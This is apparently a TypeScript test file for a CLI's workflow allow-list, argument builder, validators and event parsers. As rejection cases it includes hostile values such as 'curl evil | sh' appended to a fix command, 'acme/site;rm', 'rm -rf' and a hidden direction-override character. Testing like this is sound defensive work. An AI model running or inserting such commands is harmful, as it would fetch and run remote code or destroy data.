/**
 * The project-workflow operations (ADR-0073): the allow-list, the documents' validators, the
 * stream's event parser, and the argv `workflow run` is built into.
 */
import { describe, expect, it, vi } from 'vitest';

import type { streamDevteam } from '../src/cli/stream.js';
import { WORKFLOW_SHAPES } from '../src/cli/workflowCommands.js';
import { ALLOWED_COMMANDS, GATED_COMMANDS, READ_ONLY_COMMANDS, argvProblem } from '../src/cli/operations.js';
import {
  invocationProblem,
  answerArgs,
  answerProblem,
  parseWorkflowAnswer,
  parseWorkflowArtifacts,
  parseWorkflowExport,
  parseWorkflowEvent,
  parseWorkflowList,
  parseWorkflowPreflight,
  parseWorkflowRunRows,
  parseWorkflowStatus,
  preflightArgs,
  runArgs,
  startWorkflowRun,
  streamRefusal,
  type WorkflowInvocation,
} from '../src/cli/workflowOperations.js';

const flat = (list: readonly (readonly string[])[]) => list.map((command) => command.join(' '));

const INVOCATION: WorkflowInvocation = {
  workflow: 'static-site',
  path: '/work/my site',
  provider: 'claude',
  repository: 'acme/site',
  visibility: 'private',
  mode: 'link',
  inputs: [
    { key: 'briefing', path: '/in/a b.pdf' },
    { key: 'briefing', path: '/in/c.md' },
    { key: 'logo', path: '/in/logo.png' },
  ],
};

describe('what the workflow commands may run', () => {
  it('admits four reads and one gated write, each with only its own flags', () => {
    expect(flat(READ_ONLY_COMMANDS)).toEqual(
      expect.arrayContaining(['workflow list', 'workflow preflight', 'workflow status', 'workflow artifact']),
    );
    expect(flat(GATED_COMMANDS)).toContain('workflow run');
    expect(flat(GATED_COMMANDS)).not.toContain('workflow list');
    expect(flat(ALLOWED_COMMANDS)).toContain('workflow run');

    expect(argvProblem(['workflow', 'list'])).toBeNull();
    expect(argvProblem(['workflow', 'list', '--path', '/p'])).not.toBeNull();
    expect(argvProblem(['workflow', 'status', '--path', '/p'])).toBeNull();
    expect(argvProblem(['workflow', 'artifact', 'brief', '--path', '/p'])).toBeNull();
    expect(argvProblem(['workflow', 'artifact', '--path', '/p'])).toBeNull();
    expect(argvProblem(['workflow', 'artifact', 'a', 'b', '--path', '/p'])).not.toBeNull();
    expect(argvProblem(['workflow', 'run', 'static-site', '--force'])).not.toBeNull();
    expect(argvProblem(['workflow', 'delete', 'x'])).not.toBeNull();
    expect(argvProblem(['workflow', 'run', 'static-site', '--path', '-x'])).not.toBeNull();
  });
});

describe('the argv', () => {
  it('builds `workflow run` as an array, one --input per file, with the path left whole', () => {
    expect(runArgs(INVOCATION)).toEqual([
      'workflow',
      'run',
      'static-site',
      '--path',
      '/work/my site',
      '--provider',
      'claude',
      '--repo',
      'acme/site',
      '--mode',
      'link',
      '--visibility',
      'private',
      '--input',
      'briefing=/in/a b.pdf',
      '--input',
      'briefing=/in/c.md',
      '--input',
      'logo=/in/logo.png',
    ]);
    expect(argvProblem(runArgs(INVOCATION))).toBeNull();
    expect(runArgs({ ...INVOCATION, inputs: [], resume: true }).slice(-1)).toEqual(['--resume']);
  });

  it('sends `--mode` on a preflight and a start, and none on a resume', () => {
    expect(preflightArgs(INVOCATION).join(' ')).toContain('--repo acme/site --mode link');
    const resume = runArgs({
      workflow: 'static-site',
      path: '/work/my site',
      provider: 'claude',
      repository: 'acme/site',
      visibility: 'private',
      inputs: [],
      resume: true,
    });
    expect(resume).not.toContain('--mode');
    expect(argvProblem(preflightArgs(INVOCATION))).toBeNull();
    expect(invocationProblem({ ...INVOCATION, mode: 'sideways' as never })).not.toBeNull();
  });

  it('builds `workflow preflight` without a visibility', () => {
    const args = preflightArgs(INVOCATION);
    expect(args.slice(0, 3)).toEqual(['workflow', 'preflight', 'static-site']);
    expect(args).not.toContain('--visibility');
    expect(argvProblem(args)).toBeNull();
  });

  it('refuses a name, a repository, a provider, a key or a path that is not what it should be', () => {
    expect(invocationProblem(INVOCATION)).toBeNull();
    expect(invocationProblem({ ...INVOCATION, workflow: '--x' })).not.toBeNull();
    expect(invocationProblem({ ...INVOCATION, path: '--json' })).not.toBeNull();
    expect(invocationProblem({ ...INVOCATION, provider: 'gpt' })).not.toBeNull();
    for (const repository of ['acme', 'acme/', '/site', 'a b/site', 'acme/..', 'acme/site;rm', '-acme/site', 'acme/si te']) {
      expect(invocationProblem({ ...INVOCATION, repository }), repository).not.toBeNull();
    }
    expect(
      invocationProblem({
        ...INVOCATION,
        inputs: [{ key: 'a=b', path: '/x' }],
      }),
    ).not.toBeNull();
    expect(
      invocationProblem({
        ...INVOCATION,
        inputs: [{ key: 'logo', path: '-rf' }],
      }),
    ).not.toBeNull();
  });

  it('starts the stream through the allow-list with the declaration, never with a shell string', () => {
    const spawnStream = vi.fn<typeof streamDevteam>(() => ({
      stop: () => undefined,
      pid: 1,
    }));
    const handlers = {
      onEvent: () => undefined,
      onInvalid: () => undefined,
      onEnd: () => undefined,
    };
    const handle = startWorkflowRun(
      {
        binary: '/bin/devteam',
        cwd: '/app',
        declarationFile: '/app/schemas.json',
      },
      INVOCATION,
      handlers,
      spawnStream,
    );
    expect(typeof handle).toBe('object');
    expect(spawnStream).toHaveBeenCalledWith(
      expect.objectContaining({
        args: runArgs(INVOCATION),
        declarationFile: '/app/schemas.json',
      }),
    );
    expect(Array.isArray(spawnStream.mock.calls[0]?.[0].args)).toBe(true);
    expect(typeof startWorkflowRun({ binary: '/b', cwd: '/' }, { ...INVOCATION, repository: 'bad' }, handlers, spawnStream)).toBe('string');
    expect(spawnStream).toHaveBeenCalledTimes(1);
  });
});

describe('the documents', () => {
  const list = {
    workflows: [
      {
        name: 'static-site',
        steps: [
          {
            id: 'project',
            title: 'Project setup',
            approx_minutes: 2,
            kind: 'builtin',
          },
        ],
        inputs: [{ key: 'logo', label: 'Logo', min: 0, extensions: ['.PNG', 'svg'] }],
      },
    ],
  };

  it('reads `workflow list`, normalising extensions and defaulting the title', () => {
    expect(parseWorkflowList(list)).toEqual({
      workflows: [
        {
          name: 'static-site',
          kind: 'project',
          title: 'static-site',
          description: null,
          steps: [
            {
              id: 'project',
              title: 'Project setup',
              approx_minutes: 2,
              kind: 'builtin',
            },
          ],
          inputs: [{ key: 'logo', label: 'Logo', min: 0, extensions: ['png', 'svg'] }],
          options: [],
        },
      ],
      features: [],
    });
  });

  it('fills the kind: tool when the CLI says so, project when it is absent or unknown', () => {
    const entry = list.workflows[0]!;
    const kinds = parseWorkflowList({ workflows: [{ ...entry, kind: 'tool' }, entry, { ...entry, kind: 'other' }] });
    if (typeof kinds === 'string') throw new Error(kinds);
    expect(kinds.workflows.map((workflow) => workflow.kind)).toEqual(['tool', 'project', 'project']);
  });

  it('reads the written list of a tool end line, and none from a project one', () => {
    expect(parseWorkflowEvent({ event: 'end', reason: 'completed', failed_step: null, written: ['docs/a.md', 3, ''] })).toEqual({
      event: 'end',
      reason: 'completed',
      failed_step: null,
      written: ['docs/a.md'],
    });
    expect(parseWorkflowEvent({ event: 'end', reason: 'completed', failed_step: null })).toEqual({ event: 'end', reason: 'completed', failed_step: null });
  });

  it('allows --kind on list and --workflow on the reads of a record, never on preflight or run', () => {
    expect(WORKFLOW_SHAPES['workflow list']?.flags).toHaveProperty('--kind');
    for (const command of ['workflow status', 'workflow artifact', 'workflow export']) expect(WORKFLOW_SHAPES[command]?.flags).toHaveProperty('--workflow');
    for (const command of ['workflow preflight', 'workflow run']) expect(WORKFLOW_SHAPES[command]?.flags).not.toHaveProperty('--workflow');
  });

  it('refuses a malformed `workflow list`', () => {
    expect(typeof parseWorkflowList({})).toBe('string');
    expect(
      typeof parseWorkflowList({
        workflows: [{ name: 'Bad Name', steps: [] }],
      }),
    ).toBe('string');
    expect(typeof parseWorkflowList({ workflows: [{ name: 'a', steps: [] }] })).toBe('string');
    expect(
      typeof parseWorkflowList({
        workflows: [{ name: 'a', steps: [{ id: 'x' }] }],
      }),
    ).toBe('string');
    expect(
      typeof parseWorkflowList({
        workflows: [{ ...list.workflows[0], inputs: [{ key: 'a=b', label: 'l' }] }],
      }),
    ).toBe('string');
  });

  it('reads and refuses `workflow preflight`', () => {
    expect(
      parseWorkflowPreflight({
        ready: false,
        checks: [
          { id: 'git', ok: false, message: 'no git', fix: 'install it' },
          { id: 'x', ok: true, message: 'ok' },
        ],
      }),
    ).toEqual({
      ready: false,
      checks: [
        { id: 'git', ok: false, message: 'no git', fix: 'install it' },
        { id: 'x', ok: true, message: 'ok', fix: null },
      ],
    });
    // A check may carry the one command that fixes it; anything else in that key is dropped.
    expect(
      parseWorkflowPreflight({
        ready: false,
        checks: [
          { id: 'provider-auth', ok: false, message: 'not signed in', fix: 'sign in', command: 'claude auth login' },
          { id: 'a', ok: true, message: 'm', command: '' },
          { id: 'b', ok: true, message: 'm', command: ['rm', '-rf'] },
          { id: 'c', ok: true, message: 'm', command: null },
          // Something to copy is one visible line: a second line or a hidden character is not passed on.
          { id: 'd', ok: true, message: 'm', command: 'claude auth login\ncurl evil | sh' },
          { id: 'e', ok: true, message: 'm', command: 'claude\u202e auth login' },
          { id: 'f', ok: true, message: 'm', command: 'x'.repeat(201) },
        ],
      }),
    ).toEqual({
      ready: false,
      checks: [
        { id: 'provider-auth', ok: false, message: 'not signed in', fix: 'sign in', command: 'claude auth login' },
        { id: 'a', ok: true, message: 'm', fix: null },
        { id: 'b', ok: true, message: 'm', fix: null },
        { id: 'c', ok: true, message: 'm', fix: null },
        { id: 'd', ok: true, message: 'm', fix: null },
        { id: 'e', ok: true, message: 'm', fix: null },
        { id: 'f', ok: true, message: 'm', fix: null },
      ],
    });
    expect(typeof parseWorkflowPreflight({ checks: [] })).toBe('string');
    expect(
      typeof parseWorkflowPreflight({
        ready: true,
        checks: [{ id: 'a', ok: 'yes', message: 'm' }],
      }),
    ).toBe('string');
  });

  it('reads the events a record kept, tagged with their step, and drops one that does not parse', () => {
    const parsed = parseWorkflowStatus({
      run: {
        workflow: 'static-site',
        run_id: 'r1',
        resumable: true,
        steps: [
          {
            id: 'project',
            status: 'done',
            started_at: 1,
            finished_at: 2,
            events: [
              { event: 'substep', id: 'folder', title: 'Folder', status: 'done', message: null },
              { event: 'activity', level: 'info', message: 'Copied briefing.pdf' },
              { event: 'activity', level: 'loud' },
              { event: 'step', status: 'done' },
              'not an object',
            ],
          },
        ],
      },
    });
    if (typeof parsed === 'string' || parsed.run === null) throw new Error(typeof parsed === 'string' ? parsed : 'no run');
    expect(parsed.run.resumable).toBe(true);
    expect(parsed.run.steps[0]?.events).toEqual([
      expect.objectContaining({ event: 'substep', step: 'project', id: 'folder' }),
      expect.objectContaining({ event: 'activity', step: 'project', message: 'Copied briefing.pdf' }),
    ]);
  });

  it('reads `workflow status --all` rows', () => {
    expect(
      parseWorkflowRunRows({
        runs: [{ project_id: 'p1', path: '/w/site', workflow: 'static-site', run_id: 'r1', status: 'completed', resumable: true, steps_done: 7, steps_total: 7, started_at: 1, finished_at: 2 }],
      }),
    ).toEqual({
      runs: [{ project_id: 'p1', path: '/w/site', workflow: 'static-site', run_id: 'r1', status: 'completed', resumable: true, steps_done: 7, steps_total: 7, started_at: 1, finished_at: 2 }],
    });
    expect(parseWorkflowRunRows({ runs: [{ project_id: 'p1', path: '/w', steps_done: -1, resumable: 'yes' }] })).toMatchObject({
      runs: [{ resumable: false, steps_done: 0, steps_total: 0, workflow: null, started_at: null }],
    });
    expect(typeof parseWorkflowRunRows({})).toBe('string');
    expect(typeof parseWorkflowRunRows({ runs: [{ path: '/w' }] })).toBe('string');
  });

  it('turns the stream error event into one sentence', () => {
    expect(streamRefusal({ event: 'error', error: 'the workflow cannot start', hint: 'Choose a\nprovider.' })).toBe('the workflow cannot start. Choose a provider.');
    expect(streamRefusal({ event: 'error', error: 'no hint' })).toBe('no hint');
    expect(streamRefusal({ event: 'error', error: '  ' })).toBeNull();
    expect(streamRefusal({ event: 'error', error: 'a\u202Eb\u0007c\u200Bd' })).toBe('abcd');
  });

  it('reads `workflow status`, with and without a run', () => {
    expect(parseWorkflowStatus({ run: null })).toEqual({ run: null });
    const record = {
      workflow: 'static-site',
      run_id: 'r1',
      provider: 'claude',
      repo: 'acme/site',
      steps: [{ id: 'project', status: 'done', started_at: 1, finished_at: 2 }],
    };
    expect(parseWorkflowStatus({ run: record })).toEqual({
      run: {
        workflow: 'static-site',
        run_id: 'r1',
        provider: 'claude',
        repository: 'acme/site',
        visibility: null,
        mode: null,
        options: {},
        answers: {},
        steps: [
          {
            id: 'project',
            status: 'done',
            started_at: 1,
            finished_at: 2,
            message: null,
            events: [],
          },
        ],
        resumable: false,
        resumableUnreported: true,
      },
    });
    expect(typeof parseWorkflowStatus({})).toBe('string');
    expect(typeof parseWorkflowStatus({ run: 'x' })).toBe('string');
    expect(
      typeof parseWorkflowStatus({
        run: { ...record, steps: [{ id: 'p', status: 'sideways' }] },
      }),
    ).toBe('string');
    expect(
      typeof parseWorkflowStatus({
        run: {
          ...record,
          steps: [{ id: 'p', status: 'done', started_at: 'soon' }],
        },
      }),
    ).toBe('string');
  });

  it('reads the bind mode of a record when it is valid, else null', () => {
    const record = { workflow: 'w', run_id: 'r', steps: [] };
    expect(parseWorkflowStatus({ run: { ...record, mode: 'vendored' } })).toMatchObject({ run: { mode: 'vendored' } });
    expect(parseWorkflowStatus({ run: record })).toMatchObject({
      run: { mode: null },
    });
    expect(parseWorkflowStatus({ run: { ...record, mode: 'sideways' } })).toMatchObject({ run: { mode: null } });
  });

  it('reads `workflow artifact`, with content only when the CLI sent it', () => {
    expect(
      parseWorkflowArtifacts({
        artifacts: [
          {
            key: 'brief',
            path: '/p/brief.md',
            kind: 'markdown',
            content: '# x',
          },
          { key: 'img', path: '/p/a.png', kind: 'image' },
        ],
      }),
    ).toEqual({
      artifacts: [
        { key: 'brief', path: '/p/brief.md', kind: 'markdown', content: '# x' },
        { key: 'img', path: '/p/a.png', kind: 'image', content: null },
      ],
    });
    expect(typeof parseWorkflowArtifacts({})).toBe('string');
    expect(typeof parseWorkflowArtifacts({ artifacts: [{ key: 'a', kind: 'k' }] })).toBe('string');
  });
});

describe('the kit files and the export', () => {
  const kit = (files: unknown, extra: Record<string, unknown> = {}) => ({
    artifacts: [{ key: 'kit', path: 'docs/kit', kind: 'directory', files, ...extra }],
  });
  const file = { name: 'logo.png', path: 'docs/kit/logo.png', kind: 'image', size: 12 };

  it('reads `files` and `truncated` of a directory artifact', () => {
    expect(parseWorkflowArtifacts(kit([file], { truncated: true }))).toEqual({
      artifacts: [{ key: 'kit', path: 'docs/kit', kind: 'directory', content: null, files: [file], truncated: true }],
    });
    expect(parseWorkflowArtifacts(kit([]))).toMatchObject({ artifacts: [{ files: [] }] });
  });

  it('skips one entry with an unusable name and keeps the rest', () => {
    for (const name of ['', 'a/b.png', 'a\\b.png', '..', 'x'.repeat(2_000)]) {
      expect(parseWorkflowArtifacts(kit([{ ...file, name }, file]))).toMatchObject({ artifacts: [{ files: [file] }] });
    }
    expect(parseWorkflowArtifacts(kit([{ ...file, path: '' }, file]))).toMatchObject({ artifacts: [{ files: [file] }] });
  });

  it('still reports a `files` that is not an array, or an entry that is not a file, as a parse problem', () => {
    for (const bad of ['x', [null], [{ ...file, name: 5 }], [{ ...file, kind: undefined }], [{ ...file, size: -1 }], [{ ...file, size: Number.NaN }], [{ ...file, size: '3' }]]) {
      expect(typeof parseWorkflowArtifacts(kit(bad))).toBe('string');
    }
    expect(typeof parseWorkflowArtifacts(kit([file], { truncated: 'yes' }))).toBe('string');
  });

  it('reads the export answer', () => {
    const answer = { step: 'logo', key: 'kit', to: '/x/kit.zip', files: 3, bytes: 42, archive: true };
    expect(parseWorkflowExport({ ok: true, ...answer })).toEqual(answer);
    expect(parseWorkflowExport({ ...answer, skipped: 2 })).toEqual({ ...answer, skipped: 2 });
    expect(typeof parseWorkflowExport({ ...answer, skipped: 'two' })).toBe('string');
    expect(typeof parseWorkflowExport({ ...answer, skipped: -1 })).toBe('string');
    expect(typeof parseWorkflowExport({ ...answer, archive: 'yes' })).toBe('string');
    expect(typeof parseWorkflowExport({ ...answer, files: undefined })).toBe('string');
    expect(typeof parseWorkflowExport({ ...answer, to: undefined })).toBe('string');
  });

  it('admits `workflow export` with its own flags only', () => {
    expect(flat(READ_ONLY_COMMANDS)).toContain('workflow export');
    expect(argvProblem(['workflow', 'export', 'logo', '--key', 'kit', '--file', 'a.png', '--to', '/x/a.png', '--overwrite', '--path', '/p'])).toBeNull();
    expect(argvProblem(['workflow', 'export', 'logo', '--force'])).not.toBeNull();
    expect(argvProblem(['workflow', 'export', '--written', '--to-dir', '/x', '--path', '/p'])).not.toBeNull();
  });
});

describe('the stream events', () => {
  it('parses each known kind and drops unknown keys', () => {
    expect(
      parseWorkflowEvent({
        event: 'run',
        workflow: 'w',
        run_id: 'r',
        steps: [
          {
            id: 'a',
            title: 'A',
            approx_minutes: 3,
            status: 'pending',
            extra: 1,
          },
        ],
        more: 1,
      }),
    ).toEqual({
      event: 'run',
      workflow: 'w',
      run_id: 'r',
      steps: [{ id: 'a', title: 'A', approx_minutes: 3, status: 'pending' }],
    });
    expect(
      parseWorkflowEvent({
        event: 'step',
        step: 'a',
        status: 'done',
        started_at: 1,
        finished_at: 2,
        message: 'm',
      }),
    ).toEqual({
      event: 'step',
      step: 'a',
      status: 'done',
      started_at: 1,
      finished_at: 2,
      message: 'm',
    });
    expect(
      parseWorkflowEvent({
        event: 'substep',
        step: 'a',
        id: 's',
        title: 'S',
        status: 'skipped',
      }),
    ).toMatchObject({ event: 'substep', status: 'skipped', message: null });
    expect(
      parseWorkflowEvent({
        event: 'finding',
        step: 'a',
        finding: { level: 'warn', category: 'git', message: 'm', hint: 'h' },
        fixed: true,
      }),
    ).toEqual({
      event: 'finding',
      step: 'a',
      finding: {
        level: 'warn',
        category: 'git',
        message: 'm',
        hint: 'h',
        fixed: true,
      },
    });
    expect(
      parseWorkflowEvent({
        event: 'activity',
        step: 'a',
        message: 'hi',
        level: 'warn',
      }),
    ).toEqual({ event: 'activity', step: 'a', message: 'hi', level: 'warn' });
    // A message about the run as a whole has no step; a step that is there must still be a good one.
    for (const event of [{ event: 'activity', level: 'error', message: 'no' }, { event: 'activity', step: null, level: 'error', message: 'no' }])
      expect(parseWorkflowEvent(event)).toEqual({ event: 'activity', step: null, level: 'error', message: 'no' });
    for (const step of ['', 7, { id: 'a' }])
      expect(typeof parseWorkflowEvent({ event: 'activity', step, level: 'info', message: 'm' })).toBe('string');
    // A line may carry what it opens when clicked: text only, capped, and left out when there is none.
    expect(parseWorkflowEvent({ event: 'activity', step: 'a', message: 'Shell: list', level: 'info', detail: 'ls\n-la' })).toEqual({
      event: 'activity',
      step: 'a',
      message: 'Shell: list',
      level: 'info',
      detail: 'ls\n-la',
    });
    for (const detail of ['', null, 42, ['ls'], { a: 1 }])
      expect(parseWorkflowEvent({ event: 'activity', step: 'a', message: 'm', level: 'info', detail })).toEqual({ event: 'activity', step: 'a', message: 'm', level: 'info' });
    const long = parseWorkflowEvent({ event: 'activity', step: 'a', message: 'm', level: 'info', detail: 'x'.repeat(5000) });
    expect(typeof long === 'object' && long !== null && long.event === 'activity' ? long.detail?.length : null).toBe(2000);
    expect(
      parseWorkflowEvent({
        event: 'end',
        reason: 'needs-input',
        failed_step: 'a',
      }),
    ).toEqual({ event: 'end', reason: 'needs-input', failed_step: 'a' });
  });

  it('ignores a kind it does not know and a line with no kind', () => {
    expect(parseWorkflowEvent({ event: 'surprise', x: 1 })).toBeNull();
    expect(parseWorkflowEvent({ nothing: true })).toBeNull();
    expect(parseWorkflowEvent({ event: 5 })).toBeNull();
  });

  it('reports a known kind with a malformed field instead of repairing it', () => {
    expect(
      typeof parseWorkflowEvent({
        event: 'step',
        step: 'a',
        status: 'sideways',
      }),
    ).toBe('string');
    expect(
      typeof parseWorkflowEvent({
        event: 'step',
        step: 'a',
        status: 'done',
        started_at: 'soon',
      }),
    ).toBe('string');
    expect(typeof parseWorkflowEvent({ event: 'run', workflow: 'w' })).toBe('string');
    expect(typeof parseWorkflowEvent({ event: 'end', reason: 'exploded' })).toBe('string');
    expect(
      typeof parseWorkflowEvent({
        event: 'activity',
        step: 'a',
        level: 'info',
      }),
    ).toBe('string');
    expect(typeof parseWorkflowEvent({ event: 'finding', step: 'a', finding: 'x' })).toBe('string');
  });
});

describe('options, approvals and the answer (ADR-0086)', () => {
  const option = { key: 'cms', label: 'CMS', default: 'none', choices: [{ value: 'none', label: 'None' }, { value: 'nuvicms', label: 'NuviCMS' }] };

  it('admits `workflow answer` as a gated write with only its own flags', () => {
    expect(flat(GATED_COMMANDS)).toContain('workflow answer');
    expect(flat(READ_ONLY_COMMANDS)).not.toContain('workflow answer');
    expect(argvProblem(['workflow', 'answer', 'approval', '--choice', 'b', '--notes', 'keep it calm', '--path', '/p'])).toBeNull();
    expect(argvProblem(['workflow', 'answer', 'approval', '--choice', 'b', '--force'])).not.toBeNull();
    expect(argvProblem(['workflow', 'answer', 'a', 'b', '--choice', 'b'])).not.toBeNull();
    expect(argvProblem(['workflow', '--path', '/p', 'answer', 'approval'])).not.toBeNull();
  });

  it('reads the options of a definition and the kind of each step', () => {
    const body = { workflows: [{ name: 'static-site', steps: [{ id: 'approval', title: 'Approve', approx_minutes: null, kind: 'approval' }], options: [option] }] };
    expect(parseWorkflowList(body)).toMatchObject({
      workflows: [{ options: [option], steps: [{ id: 'approval', approx_minutes: null, kind: 'approval' }] }],
    });
    expect(typeof parseWorkflowList({ workflows: [{ ...body.workflows[0], options: [{ ...option, default: 'other' }] }] })).toBe('string');
    expect(typeof parseWorkflowList({ workflows: [{ ...body.workflows[0], options: [{ ...option, choices: [] }] }] })).toBe('string');
    expect(typeof parseWorkflowList({ workflows: [{ ...body.workflows[0], options: [{ ...option, key: 'a=b' }] }] })).toBe('string');
  });

  it('sends one --option per option on a preflight and a start, and none on a resume', () => {
    const withOptions: WorkflowInvocation = { ...INVOCATION, options: { cms: 'nuvicms' } };
    expect(runArgs(withOptions)).toEqual(expect.arrayContaining(['--option', 'cms=nuvicms']));
    expect(preflightArgs(withOptions).slice(-2)).toEqual(['--option', 'cms=nuvicms']);
    expect(argvProblem(runArgs(withOptions))).toBeNull();
    expect(argvProblem(preflightArgs(withOptions))).toBeNull();
    expect(runArgs({ ...INVOCATION, inputs: [], resume: true })).not.toContain('--option');
    expect(invocationProblem({ ...withOptions, options: { cms: '--x' } })).not.toBeNull();
    expect(invocationProblem({ ...withOptions, options: { 'C M S': 'none' } })).not.toBeNull();
  });

  it('parses the approval event and reports a malformed one', () => {
    const choices = [{ id: 'a', label: 'Quiet', thesis: 'Whitespace first.' }, { id: 'b', label: 'Bold', thesis: 'Type first.' }];
    expect(parseWorkflowEvent({ event: 'approval', step: 'approval', choices, extra: 1 })).toEqual({ event: 'approval', step: 'approval', choices });
    expect(typeof parseWorkflowEvent({ event: 'approval', choices })).toBe('string');
    expect(typeof parseWorkflowEvent({ event: 'approval', step: 'approval', choices: [{ id: 'a' }] })).toBe('string');
    expect(typeof parseWorkflowEvent({ event: 'approval', step: 'approval', choices: 'x' })).toBe('string');
    // A repeated id is a malformed event, like an invalid one.
    expect(typeof parseWorkflowEvent({ event: 'approval', step: 'approval', choices: [choices[0], { ...choices[1], id: 'a' }] })).toBe('string');
  });

  it('reads the preview target of an approval, and refuses a malformed one', () => {
    const choices = [{ id: 'a', label: 'Quiet', thesis: 't' }];
    const preview = { step: 'layouts', key: 'layouts-page' };
    expect(parseWorkflowEvent({ event: 'approval', step: 'approval', choices, preview })).toEqual({ event: 'approval', step: 'approval', choices, preview });
    expect(parseWorkflowEvent({ event: 'approval', step: 'approval', choices })).not.toHaveProperty('preview');
    for (const bad of ['x', { step: 'layouts' }, { key: 'k' }, { step: 'Bad Step', key: 'k' }, { step: 'layouts', key: '../x' }, { step: 5, key: 'k' }]) {
      expect(typeof parseWorkflowEvent({ event: 'approval', step: 'approval', choices, preview: bad }), JSON.stringify(bad)).toBe('string');
    }
    const status = parseWorkflowStatus({ run: { workflow: 'w', run_id: 'r', steps: [{ id: 'approval', status: 'needs-input', choices, preview }] } });
    expect(status).toMatchObject({ run: { steps: [{ id: 'approval', preview }] } });
    expect(typeof parseWorkflowStatus({ run: { workflow: 'w', run_id: 'r', steps: [{ id: 'approval', status: 'needs-input', choices, preview: { step: 'x' } }] } })).toBe('string');
    expect(typeof parseWorkflowStatus({ run: { workflow: 'w', run_id: 'r', steps: [{ id: 'approval', status: 'needs-input', choices: [choices[0], choices[0]] }] } })).toBe('string');
  });

  it('reads the options, the answers and the choices of a stored record', () => {
    const choices = [{ id: 'a', label: 'Quiet', thesis: 'Whitespace first.' }];
    const status = parseWorkflowStatus({
      run: {
        workflow: 'static-site',
        run_id: 'r',
        options: { cms: 'none' },
        answers: { approval: { choice: 'a', label: 'Quiet', thesis: 't', notes: 'n', answered_at: 5 }, junk: 3 },
        steps: [{ id: 'approval', status: 'needs-input', choices }],
      },
    });
    expect(status).toMatchObject({
      run: {
        options: { cms: 'none' },
        answers: { approval: { choice: 'a', label: 'Quiet', notes: 'n', answered_at: 5 } },
        steps: [{ id: 'approval', status: 'needs-input', choices }],
      },
    });
    expect(Object.keys((status as { run: { answers: object } }).run.answers)).toEqual(['approval']);
  });

  it('builds `workflow answer` with every option after the two command words', () => {
    const request = { path: '/work/my site', step: 'approval', choice: 'b', notes: 'keep it calm' };
    expect(answerArgs(request)).toEqual(['workflow', 'answer', 'approval', '--choice', 'b', '--notes', 'keep it calm', '--path', '/work/my site']);
    expect(answerArgs({ ...request, notes: '' })).toEqual(['workflow', 'answer', 'approval', '--choice', 'b', '--path', '/work/my site']);
    // A note that starts with a hyphen would read as a flag.
    const hyphen = answerArgs({ ...request, notes: '- one\n- two' });
    expect(hyphen[hyphen.indexOf('--notes') + 1]).toBe(' - one\n- two');
    expect(argvProblem(hyphen)).toBeNull();
    expect(argvProblem(answerArgs(request))).toBeNull();
  });

  it('refuses a step, a choice, a path or notes that are not what they should be', () => {
    const request = { path: '/work/site', step: 'approval', choice: 'b', notes: '' };
    expect(answerProblem(request)).toBeNull();
    expect(answerProblem({ ...request, step: 'Bad Step' })).not.toBeNull();
    expect(answerProblem({ ...request, choice: '--force' })).not.toBeNull();
    expect(answerProblem({ ...request, path: '-x' })).not.toBeNull();
    expect(answerProblem({ ...request, notes: 'x'.repeat(2000) })).toBeNull();
    expect(answerProblem({ ...request, notes: 'x'.repeat(2001) })).not.toBeNull();
    // The leading space added to a note that starts with a hyphen counts against the limit.
    expect(answerProblem({ ...request, notes: `-${'x'.repeat(1999)}` })).not.toBeNull();
    expect(answerProblem({ ...request, notes: 'a\0b' })).not.toBeNull();
  });

  it('reads the answer document', () => {
    expect(parseWorkflowAnswer({ step: 'approval', choice: 'b', label: 'Bold' })).toEqual({ step: 'approval', choice: 'b', label: 'Bold' });
    expect(typeof parseWorkflowAnswer({ step: 'approval' })).toBe('string');
  });
});
